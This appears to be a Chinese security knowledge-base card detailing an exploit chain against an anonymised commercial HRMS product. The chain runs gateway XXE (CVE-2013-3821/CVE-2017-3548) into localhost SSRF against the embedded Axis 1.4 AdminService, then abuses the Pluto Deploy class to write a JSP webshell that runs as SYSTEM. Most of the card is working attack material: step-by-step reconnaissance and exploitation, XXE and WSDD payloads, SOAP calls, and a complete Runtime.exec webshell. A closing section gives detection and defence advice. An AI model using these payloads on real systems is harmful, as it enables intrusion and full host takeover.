---
id: web-java-component-hrms-xxe-axis14-adminservice-pluto-deploy-copy-jsp-rce
title: 某商业 HRMS 应用集成网关 XXE（CVE-2013-3821/CVE-2017-3548）经 localhost SSRF 绕过 IP 限制打内嵌 Axis 1.4 AdminService，部署 Pluto Deploy 类 copy/addToEntityReg 篡改 XML 落 JSP 得 SYSTEM RCE
type: scenario
domain: web
path: web/java/component
technique: hrms-igw-xxe-axis14-adminservice-pluto-deploy-xml-copy-jsp-rce
tags:
- java
- xxe
- ssrf
- axis
- adminservice
- webshell
- jsp
- file-write
- localhost
- hrms
- erp
- pluto
- rce
cve:
- CVE-2013-3821
- CVE-2017-3548
affected_versions: 原文称可能影响当时所有版本（未给出具体版本区间）
severity: critical
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1503
  verified_at: '2026-12-22T03:25:30+08:00'
  notes: 已对照原文与 3 张图核对：CVE-2013-3821 与 CVE-2017-3548 两个 XXE 入口、Cookie 名泄漏本机端口、Axis 查询串转 SOAP 与注释前缀技巧、门户 Deploy 类 copy/addToEntityReg 追加 XML 落 JSP 的整链步骤与原文 exploit 一致；原文明确称可能影响当时所有版本，affected_versions 表述予以保留；与既有同族 Axis AdminService 写文件卡比对为关联（入口/产品/部署类/协议技巧均不同）非重复链。
url: /docs/web/java/component/web-java-component-hrms-xxe-axis14-adminservice-pluto-deploy-copy-jsp-rce/
draft: false
kb_aliases:
- HRMS 集成网关 XXE 到 RCE
- HttpListeningConnector XXE SSRF 内嵌 Axis AdminService
- Pluto Deploy copy addToEntityReg XML 追加 JSP
- Axis AdminService GET 参数转 SOAP
- XML 注释 !--> 构造 Axis SOAP 技巧
- CVE-2013-3821 利用链
- CVE-2017-3548
---

## 一句话结论

某商业 HRMS（人力资源管理系统）应用的集成网关 XML 监听接口存在 XXE（CVE-2013-3821 的 `HttpListeningConnector`；CVE-2017-3548 在另一 `<app>ServiceListeningConnector`），攻击者借其让应用服务器自己以 GET 请求 `http://localhost:<port>/<portal>/services/AdminService?...`（Axis 查询参数会被转成 SOAP 报文），绕过内嵌 Apache Axis 1.4「AdminService 只允许本机 IP 访问」的限制，向 Axis 部署一个以应用自带类 `org.apache.pluto.portalImpl.Deploy` 为 className 的 `java:RPC` 服务；再调用它的 `copy(file1,file2)` 做任意文件复制、用 `addToEntityReg`（经 `main` 数组参数走到）向 XML 尾部追加数据：把 `WEB-INF/data/portletentityregistry.xml` 复制到临时目录、追加 JSP 代码、再复制到 Web 根 `<online>` 上下文并以 `.jsp` 命名，访问该 JSP 即以 `NT AUTHORITY\SYSTEM` 权限执行任意命令（原文附公开 exploit，实测拿到 SYSTEM shell）。

## 原理

- **入口 XXE（CVE-2013-3821 / CVE-2017-3548）**：集成网关把监听连接器收到的 XML 直接交给允许 DOCTYPE/外部实体的解析器。`/<IGW>/HttpListeningConnector` 接收 `IBRequest`：`<!DOCTYPE IBRequest [<!ENTITY x SYSTEM "URL">]>` 之后若在 `<ExternalOperationName>&x;</ExternalOperationName>` 引用该实体，解析时服务器会向 `URL` 发起 GET（CVE-2013-3821）；`/<IGW>/<app>ServiceListeningConnector` 对 `<!DOCTYPE a PUBLIC "-//B/A/EN" "C:\windows">` 这类外部 DTD 同样解析（CVE-2017-3548）。两者不只是读文件，更能让请求由应用服务器（127.0.0.1）发出。
- **为什么必须走 XXE**：应用内嵌 Apache Axis 1.4，管理服务 `AdminService`（`/<portal>/services/AdminService`）对非本机 IP 做了屏蔽，但本机访问不需要任何口令/认证。外网直接 POST 部署请求会被拒；而 XXE 外部实体发出的 GET 是应用自己访问 localhost，落在「本机」信任面内，因而可以管理 Axis（原文：利用 XXE 绕过防火墙规则或身份验证检查）。
- **本机端口从 Cookie 名泄漏**：访问应用页面后的 `Set-Cookie` 里，会话 Cookie 名形如 `SNP<site>-<port>-PORTAL-<P>JSESSIONID`——Cookie 名称本身带本机 host 段与端口段（原文示例含 `51500`）。exploit 对 Cookie 名 `split('-')` 取第二段作为 local port，据此拼出 `http://localhost:<port>/...`。
- **把 SOAP 塞进 GET（Axis 查询串 → SOAP）**：Axis 的 `AxisServer` 在收到查询串时会自动拼 SOAP：`method` 参数值作方法元素名、其余每个参数各成一个 `<param>value</param>` 子元素，再整体包成 `<method>...</method>` 放进 `<soapenv:Envelope><soapenv:Body>`。要从 GET 传带属性/子元素的 XML，只能把整段标签塞进 `method` 值，但 Axis 会把 `"<"+method+">"` 与 `"</"+method+">"` 各拼一遍，同一段 payload 生成两份、拼出非法 XML（原文 `?method=myMethod+attr="x"><test>y</test></myMethod` → `<myMethod attr="x"><test>y</test></myMethod>` 后又跟一份 `</myMethod attr="x"><test>y</test></myMethod>`）。解法：`method` 值前加 `!-->`，`"<"+!-->...` 形成 `<!--` 开头、第二份的 `</!-->` 处出现 `-->` 闭合注释，第一份被注释掉、第二份只被解析一次（exploit 的 `psoap()`：`'!-->%s' % payload[:-1]`，即先去掉 payload 末尾 `>` 再交给 Axis 补齐）。
- **为什么能落 JSP**：Axis 部署 WSDD 时可把应用 classpath 上任意类暴露为 `java:RPC` 服务：`<service name="..." provider="java:RPC"><parameter name="className" value="..."/><parameter name="allowedMethods" value="*"/></service>`（不能上传自定义类，只能用应用已有类）。门户自带实现 `org.apache.pluto.portalImpl.Deploy` 有两个可利用公有方法：`copy(file1, file2)` 任意文件复制；`addToEntityReg(String[])` 允许向 XML 文件结尾追加任意数据（exploit 对 `api:main` 传入 `[tmp_path, tmp_dir, tmp_dir + ".war", "something", "-addToEntityReg", PAYLOAD]` 六元素字符串数组走到该逻辑）。`<portal>.war/WEB-INF/data/portletentityregistry.xml` 是现成 XML：先 `copy` 到 `../`×20 下的 `TEMP/<rand>/<...>/portletentityregistry.xml`，追加一段 JSP scriptlet，再 `copy` 到 `./applications/<vendor>/<online>.war/<rand>.jsp`；Web 容器把 `.jsp` 当 JSP 编译，XML 文本原样输出、追加的 `<% ... %>` 被执行，JSP 从请求参数 `c` 取命令用 `Runtime.exec` 执行并回显 → webshell。
- **版本与路径细节**：exploit 的 `war_path(name)` 在应用配套工具包的版本 ≥ 8.50 时拼 `.war` 后缀（`./applications/<vendor>/<portal>.war`），更老版本不带；注释自述该目录布局只是按少量审计实例猜测、可能不准。原文称该问题「可能影响当前所有版本」。

## 触发条件

- 目标为该商业 HRMS 应用，`/<IGW>/HttpListeningConnector`（或 `<app>ServiceListeningConnector`）对攻击者可达，且其 XML 解析允许 DOCTYPE 与外部实体。
- 应用内嵌 Apache Axis 1.4，`/<portal>/services/AdminService` 存在：对外部 IP 屏蔽、对 localhost 无认证（正是 XXE 要绕的点）；部署后的新服务 `/<portal>/services/<svc>` 可从攻击者侧直接访问（原文 exploit 的 copy/main 调用是直接 POST）。
- 应用 classpath 含 `org.apache.pluto.portalImpl.Deploy`；`./applications/<vendor>/` 目录结构与 war 布局符合预期（`<portal>.war` 等）；Web 容器会解析新写入的 `.jsp`。
- 应用进程对 `./applications/<vendor>/`、临时目录（`TEMP`）与 Web 根可写；能从 Set-Cookie 名读出本机端口（或已知端口）。

## 利用步骤

1. 侦察：GET `/` 从页面中的 `/<site>/signon.html` 取得站点 ID；GET `/<site>/signon.html`，从 `Set-Cookie` 的 Cookie 名 `SNP<site>-<port>-PORTAL-...` 读出本机端口；GET `/<hub-ctx>/hub` 用正则 `Registered Hosts Summary - ([0-9\.]+)` 读版本（决定 war 路径带不带 `.war`）。
2. 构造部署：WSDD `deployment`（随机 service 名、`provider="java:RPC"`、`className="org.apache.pluto.portalImpl.Deploy"`、`allowedMethods="*"`）压成单行 → 去掉末尾 `>` → 前置 `!-->` → URL 编码后拼为 `http://localhost:<port>/<portal>/services/AdminService?method=<payload>`。
3. 经 XXE SSRF 部署：把上一步 URL 放进 `IBRequest` 的外部实体 SYSTEM 值，`<ExternalOperationName>&x;</ExternalOperationName>` 引用，POST `/<IGW>/HttpListeningConnector`；解析时应用以 GET 访问 localhost AdminService，完成服务注册。
4. 验证部署：GET `/<portal>/services`，响应中出现新建服务名即成功。
5. 复制原 XML：直接 POST `/<portal>/services/<svc>` 发 SOAP `copy(in0,in1)`：in0=`./applications/<vendor>/<portal>.war/WEB-INF/data/portletentityregistry.xml`，in1=`../`×20 + `TEMP/<rand>/WEB-INF/data/portletentityregistry.xml`。
6. 追加 JSP：POST 同一服务 `api:main`（`api:in0` 为 6 个 `item` 字符串：`../`×20+`TEMP`、`<rand>`、`<rand>.war`、`something`、`-addToEntityReg`、CDATA 包裹的 JSP payload），把 payload 追加到该 XML 尾部。
7. 落 JSP：再次 POST `copy(in0=临时目录 XML, in1=./applications/<vendor>/<online>.war/<rand>.jsp)`。
8. 访问 `/<online>/<rand>.jsp?c=whoami`：JSP 执行命令并回显，进程权限为 `NT AUTHORITY\SYSTEM`。
9. 收尾：经 XXE 发 `undeployment` 反部署临时服务（exploit 的 finally 中 `service_undeploy()`），删除 JSP。

## PoC

```xml
<!-- 1) XXE（CVE-2013-3821 形式）：POST /<IGW>/HttpListeningConnector，实体 URL 指向 localhost AdminService 的 GET 调用 -->
<?xml version="1.0"?>
<!DOCTYPE IBRequest [
<!ENTITY x SYSTEM "http://localhost:<port>/<portal>/services/AdminService?method=...">
]>
<IBRequest>
   <ExternalOperationName>&x;</ExternalOperationName>
   <OperationType/>
   <From><RequestingNode/><Password/><OrigUser/><OrigNode/><OrigProcess/><OrigTimeStamp/></From>
   <To><FinalDestination/><DestinationNode/><SubChannel/></To>
   <ContentSections><ContentSection><NonRepudiation/><MessageVersion/>
       <Data><![CDATA[any]]></Data>
   </ContentSection></ContentSections>
</IBRequest>
```

```http
POST /<IGW>/<app>ServiceListeningConnector HTTP/1.1
Content-Type: application/xml

<!DOCTYPE a PUBLIC "-//B/A/EN" "C:\windows">
```

```text
# 2) GET 参数转 SOAP：method 值 = '!-->' + '<ns1:deployment ...>...</ns1:deployment' 去掉末尾 '>'
#    Axis 拼成（第一份被注释掉，第二份解析一次）：
#    <soapenv:Body>
#    <!--><ns1:deployment ...>...</ns1:deployment>
#    </!--><ns1:deployment ...>...</ns1:deployment>
#    </soapenv:Body>
```

```xml
<!-- deployment payload：压缩为单行、URL 编码后放进 method= -->
<ns1:deployment xmlns="http://xml.apache.org/axis/wsdd/"
  xmlns:java="http://xml.apache.org/axis/wsdd/providers/java"
  xmlns:ns1="http://xml.apache.org/axis/wsdd/">
  <ns1:service name="<SVC>" provider="java:RPC">
    <ns1:parameter name="className" value="org.apache.pluto.portalImpl.Deploy"/>
    <ns1:parameter name="allowedMethods" value="*"/>
  </ns1:service>
</ns1:deployment>
```

```xml
<!-- 3) 直接 POST /<portal>/services/<SVC> 调用 copy：原 XML -> TEMP -->
<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
 xmlns:api="http://127.0.0.1/Integrics/Enswitch/API"
 xmlns:xsd="http://www.w3.org/2001/XMLSchema"
 xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
 <soapenv:Body>
  <api:copy soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
   <in0 xsi:type="xsd:string">./applications/<vendor>/<portal>.war/WEB-INF/data/portletentityregistry.xml</in0>
   <in1 xsi:type="xsd:string">../x20/TEMP/<rand>/WEB-INF/data/portletentityregistry.xml</in1>
  </api:copy>
 </soapenv:Body>
</soapenv:Envelope>
```

```xml
<!-- 4) api:main 追加 JSP 到 XML 尾部（api:in0 内是 6 个 xsd:string item） -->
<api:main soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
  <api:in0>
    <item xsi:type="xsd:string">../x20/TEMP</item>
    <item xsi:type="xsd:string"><rand></item>
    <item xsi:type="xsd:string"><rand>.war</item>
    <item xsi:type="xsd:string">something</item>
    <item xsi:type="xsd:string">-addToEntityReg</item>
    <item xsi:type="xsd:string"><![CDATA[<%@ page import="java.util.*,java.io.*"%><% if (request.getParameter("c") != null) { Process p = Runtime.getRuntime().exec(request.getParameter("c")); DataInputStream dis = new DataInputStream(p.getInputStream()); String disr = dis.readLine(); while ( disr != null ) { out.println(disr); disr = dis.readLine(); }; p.destroy(); }%>]]></item>
  </api:in0>
</api:main>
```

```text
# 5) 再 copy 一次：TEMP 的 XML -> ./applications/<vendor>/<online>.war/<rand>.jsp
# 6) GET /<online>/<rand>.jsp?c=whoami  -> 回显命令输出，权限 NT AUTHORITY\SYSTEM
# 7) undeployment（经 XXE）：<undeployment ...><ns1:service name="<SVC>"/></undeployment>
```

说明：原文路径前缀与 Cookie 名中的产品/厂商缩写已按匿名化规则占位为 `<IGW>`（集成网关上下文）、`<portal>`（门户上下文）、`<online>`（在线应用上下文）、`<app>`、`<vendor>`；`../x20` 表示 20 层 `../` 的临时目录逃逸（exploit 的 `'../' * 20 + 'TEMP'`）。原文附完整 Python exploit（命令行参数为目标根地址，requests 发请求，`check_all()` → `service_deploy()` → `build_shell()`）。

## 变体与关联

- **同类对照（Axis 1.4 AdminService + XXE SSRF 落 JSP）**：既有卡 `web-java-component-axis14-adminservice-deploy-classpath-method-file-write` 走「业务 `SAXBuilder` XXE → 内网 Axis AdminService → 部署业务 `FileUtil.writeFileContent` 写 JSP」；本卡是产品化版本：入口为集成网关 XXE、端口从 Cookie 名泄漏、部署的是应用自带 `org.apache.pluto.portalImpl.Deploy`（`copy` + `addToEntityReg` 改 XML 再落 JSP），并补上 GET→SOAP 查询串转换与 `!-->` 注释技巧，环境/触发/手法均不同、互补。
- **关联（Axis AdminService 的其他 sink/入口）**：`web-java-component-axis14-adminservice-freemarker-execute-rce`（部署模板工具类 Execute 直接 RCE）、`web-java-component-axis14-adminservice-servicefactory-jndi-lookup`（ServiceFactory JNDI）、`web-java-component-cve-2019-0227-axis14-stockquoteservice-redirect-ssrf-adminservice-rce`（默认示例过期域名重定向 SSRF → localhost AdminService，同「本机信任边界」思路）。
- **入口原语**：既有集成网关 XXE 卡（web/generic/xxe 目录，覆盖两个监听连接器的 XXE 外带/canary）——本卡把它当作打 localhost 的 SSRF 入口，重心在后续 Axis 链与落 JSP。
- **变体**：AdminService 若对外可达可省掉 XXE，直接 POST SOAP 部署；classpath 上有别的带副作用公有方法的类（模板引擎 Execute、可写文件工具类）可替换 `Deploy` 作为 sink；版本 < 8.50 时 war 路径不带 `.war`；`applications/<vendor>/` 布局是 exploit 对少量样本的猜测，需按目标校准。
- **思路迁移**：「管理接口只允许 localhost」+「应用自身有 SSRF/XXE」是通用绕过模式；「Axis 查询串转 SOAP」+ `!-->` 注释技巧可用于任何只能发 GET 的 SSRF/XXE 原语去调 Axis 管理端。

## 检测与防御

- **修 XXE**：集成网关 XML 解析器禁用 DOCTYPE 与外部实体（`disallow-doctype-decl`、`external-general-entities=false`、`external-parameter-entities=false`）；网关请求体检测 `<!DOCTYPE`、`<!ENTITY`。
- **Axis 管理面**：关闭/删除 `AdminService` 或加口令认证；不要以「来源 IP 是 localhost」作为唯一鉴权；禁止 `allowedMethods="*"` 暴露任意 classpath 类；升级或移除内嵌 Axis 1.4。
- **最小权限与隔离**：应用进程账号不可写 `./applications/<vendor>/` 的 war 目录；限制对 `TEMP`、`WEB-INF/data` 的写；用主机防火墙限制应用进程主动访问本机管理端口，或把管理端口绑定到隔离地址/账号。
- **检测**：到集成网关的 POST 含 `DOCTYPE`/`ENTITY`；应用日志出现来源 127.0.0.1 的 `GET /<portal>/services/AdminService?method=...`，`/<portal>/services` 列表出现未知服务名；`portletentityregistry.xml` 被复制到 `TEMP`；SOAP 参数含 `-addToEntityReg`、`api:copy` 入参含多层 `../` 或 `.jsp`；`/<online>/` 下新增 `.jsp` 文件；`NT AUTHORITY\SYSTEM` 子进程执行。
- **响应**：清理临时服务（`undeployment`）、删除落盘 JSP、排查 `applications` 与临时目录改动、修补网关 XXE 后评估主机是否被持久化。
